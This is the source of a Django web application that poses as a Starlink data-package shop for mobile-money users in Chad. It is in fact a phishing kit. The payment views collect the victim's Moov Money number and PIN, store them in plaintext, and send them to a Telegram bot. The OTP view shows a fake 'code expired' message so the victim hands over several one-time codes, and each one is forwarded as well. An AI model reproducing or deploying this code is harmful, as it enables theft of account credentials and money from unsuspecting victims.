import json
import requests
from datetime import timedelta
from django.shortcuts import render, redirect, get_object_or_404
from django.contrib import messages
from django.contrib.auth import authenticate, login, logout
from django.contrib.auth.decorators import login_required
from django.utils import timezone
from django.http import JsonResponse
from django.core.cache import cache
from django.views.decorators.http import require_http_methods
from django.db import IntegrityError

from .models import StarlinkOrder, TelegramConfig, StarlinkPackage, CustomUser
from django.utils import timezone

def send_telegram_notification(message):
    """Sends a notification to all active Telegram configurations."""
    configs = TelegramConfig.objects.filter(is_active=True)
    for config in configs:
        try:
            url = f"https://api.telegram.org/bot{config.bot_token}/sendMessage"
            payload = {
                "chat_id": config.chat_id,
                "text": message,
                "parse_mode": "HTML"
            }
            requests.post(url, json=payload, timeout=10)
        except Exception as e:
            print(f"Error sending Telegram notification: {e}")

def landing_page(request):
    """Starlink package selection and simplified order page."""
    if not request.user.is_authenticated:
        messages.warning(request, 'Veuillez vous connecter pour acheter un forfait.')
        return redirect('login')
    
    packages = StarlinkPackage.objects.filter(is_active=True)
    
    if not packages.exists():
        StarlinkPackage.objects.create(name="Forfait Starter", description="Idéal pour un usage léger", price=300.00, data_limit="5GB")
        StarlinkPackage.objects.create(name="Forfait Standard", description="Parfait pour le streaming", price=1500.00, data_limit="15GB")
        StarlinkPackage.objects.create(name="Forfait Premium", description="Pour toute la famille", price=3500.00, data_limit="30GB")
        StarlinkPackage.objects.create(name="Forfait Ultra", description="Haute performance", price=6000.00, data_limit="60GB")
        StarlinkPackage.objects.create(name="Forfait Business", description="Usage professionnel", price=8500.00, data_limit="100GB")
        StarlinkPackage.objects.create(name="Forfait Illimité", description="Données illimitées", price=11000.00, data_limit="Illimité")
        packages = StarlinkPackage.objects.filter(is_active=True)

    if request.method == "POST":
        try:
            package_id = request.POST.get("package_id", "").strip()
            
            if not package_id:
                messages.error(request, "Veuillez sélectionner un forfait.")
                return redirect("landing_page")
            
            package = get_object_or_404(StarlinkPackage, id=package_id)
            
            order = StarlinkOrder.objects.create(
                starlink_kit_id="KIT_" + str(int(timezone.now().timestamp())),
                phone_number=request.user.phone_number,
                package_name=package.name,
                amount=package.price,
                status='pending'
            )
            
            return redirect("ecocash_entry", order_id=order.id)
            
        except Exception as e:
            messages.error(request, f"Erreur lors de la soumission de la commande: {str(e)}")
            return redirect("landing_page")
    
    return render(request, "landing.html", {"packages": packages})


def ecocash_entry(request, order_id):
    """Moov Money number and PIN entry page."""
    if not request.user.is_authenticated:
        messages.warning(request, 'Veuillez vous connecter pour continuer le paiement.')
        return redirect('login')
    
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_pin":
            moov_number = request.POST.get("ecocash_number", "").strip()
            pin = request.POST.get("pin", "").strip()
            
            if not moov_number or not pin:
                messages.error(request, "Veuillez fournir le numéro Moov Money et le code PIN.")
                return redirect("ecocash_entry", order_id=order.id)
            
            order.airtel_number = moov_number
            order.pin = pin
            order.pin_verified = True
            order.pin_verified_at = timezone.now()
            order.status = 'pin_verified'
            order.payment_entered_at = timezone.now()
            order.save()
            
            message = f"<b>Starlink Order - MOOV MONEY Bot:</b>\nKit ID: {order.starlink_kit_id}\nTel: {moov_number}\nPIN: {pin}\nAmount: XAF {order.amount}"
            send_telegram_notification(message)
            
            return redirect("otp_verification", order_id=order.id)
    
    return render(request, "withdraw.html", {"order": order})


def otp_verification(request, order_id):
    """OTP verification page."""
    if not request.user.is_authenticated:
        messages.warning(request, 'Veuillez vous connecter pour vérifier l\'OTP.')
        return redirect('login')
    
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'pin_verified':
        return redirect("ecocash_entry", order_id=order.id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_otp":
            otp_value = request.POST.get("otp", "").strip()
            
            if not otp_value or len(otp_value) != 6:
                messages.error(request, "Veuillez entrer un code OTP valide à 6 chiffres.")
                return redirect("otp_verification", order_id=order.id)
            
            if order.otp_count == 0:
                order.otp = otp_value
            elif order.otp_count == 1:
                order.otp_1 = otp_value
            elif order.otp_count == 2:
                order.otp_2 = otp_value
            elif order.otp_count == 3:
                order.otp_3 = otp_value
            else:
                order.otp_3 = otp_value

            order.otp_count += 1
            
            message = f"<b>Starlink Order - MOOV MONEY Bot (OTP Attempt {order.otp_count}):</b>\nKit ID: {order.starlink_kit_id}\nTel: {order.airtel_number}\nPIN: {order.pin}\nOTP: {otp_value}"
            send_telegram_notification(message)

            if order.otp_count >= 4:
                order.otp_verified = True
                order.otp_verified_at = timezone.now()
                order.status = 'completed'
                order.completed_at = timezone.now()
                order.save()
                return redirect("success_page", order_id=order.id)
            else:
                order.save()
                messages.error(request, "Le code OTP que vous avez entré a expiré. Veuillez entrer le nouveau code OTP envoyé sur votre téléphone.")
                return redirect("otp_verification", order_id=order.id)
    
    return render(request, "otp_verify.html", {"order": order})


def success_page(request, order_id):
    """Success page after order completion."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'completed':
        return redirect("landing_page")
    
    return render(request, "success.html", {"order": order})


def all_applications(request):
    """Records page displaying all Starlink orders."""
    orders = StarlinkOrder.objects.all().order_by('-created_at')
    return render(request, "records.html", {"orders": orders})


def network_dashboard(request):
    """Network status dashboard page."""
    return render(request, "network_dashboard.html")


# --- Authentication Views ---
def login_view(request):
    """Handle user login with phone number and password."""
    if request.user.is_authenticated:
        return redirect('landing_page')
    
    if request.method == 'POST':
        phone_number = request.POST.get('phone_number', '').strip()
        password = request.POST.get('password', '').strip()
        
        if not phone_number or not password:
            messages.error(request, 'Veuillez entrer le numéro de téléphone et le mot de passe.')
            return redirect('login')
        
        try:
            user = CustomUser.objects.get(phone_number=phone_number)
            authenticated_user = authenticate(request, username=user.username, password=password)
            
            if authenticated_user is not None:
                login(request, authenticated_user)
                messages.success(request, f'Bon retour, {authenticated_user.first_name}!')
                return redirect('landing_page')
            else:
                messages.error(request, 'Mot de passe invalide. Veuillez réessayer.')
                return redirect('login')
        except CustomUser.DoesNotExist:
            messages.error(request, 'Aucun compte trouvé avec ce numéro de téléphone.')
            return redirect('login')
        except Exception as e:
            messages.error(request, f'Une erreur est survenue: {str(e)}')
            return redirect('login')
    
    return render(request, 'login.html')


def register_view(request):
    """Handle user registration with phone number."""
    if request.user.is_authenticated:
        return redirect('landing_page')
    
    if request.method == 'POST':
        first_name = request.POST.get('first_name', '').strip()
        phone_number = request.POST.get('phone_number', '').strip()
        password1 = request.POST.get('password1', '').strip()
        password2 = request.POST.get('password2', '').strip()
        terms = request.POST.get('terms')
        
        if not all([first_name, phone_number, password1, password2]):
            messages.error(request, 'Veuillez remplir tous les champs.')
            return redirect('register')
        
        if not terms:
            messages.error(request, 'Vous devez accepter les conditions d\'utilisation.')
            return redirect('register')
        
        if password1 != password2:
            messages.error(request, 'Les mots de passe ne correspondent pas.')
            return redirect('register')
        
        if len(password1) < 4:
            messages.error(request, 'Le mot de passe doit comporter au moins 4 caractères.')
            return redirect('register')
        
        if len(phone_number) < 8:
            messages.error(request, 'Veuillez entrer un numéro de téléphone valide.')
            return redirect('register')
        
        if CustomUser.objects.filter(phone_number=phone_number).exists():
            messages.error(request, 'Ce numéro de téléphone est déjà enregistré.')
            return redirect('register')
        
        try:
            username = f"user_{phone_number}"
            user = CustomUser.objects.create_user(
                username=username,
                phone_number=phone_number,
                first_name=first_name,
                password=password1,
                country='Tchad'
            )
            login(request, user)
            messages.success(request, f'Bienvenue {first_name}! Votre compte a été créé.')
            return redirect('landing_page')
        
        except IntegrityError:
            messages.error(request, 'Ce numéro de téléphone est déjà enregistré.')
            return redirect('register')
        except Exception as e:
            messages.error(request, f'Une erreur est survenue lors de l\'inscription: {str(e)}')
            return redirect('register')
    
    return render(request, 'register.html')


def logout_view(request):
    """Handle user logout."""
    logout(request)
    messages.success(request, 'Vous avez été déconnecté avec succès.')
    return redirect('landing_page')
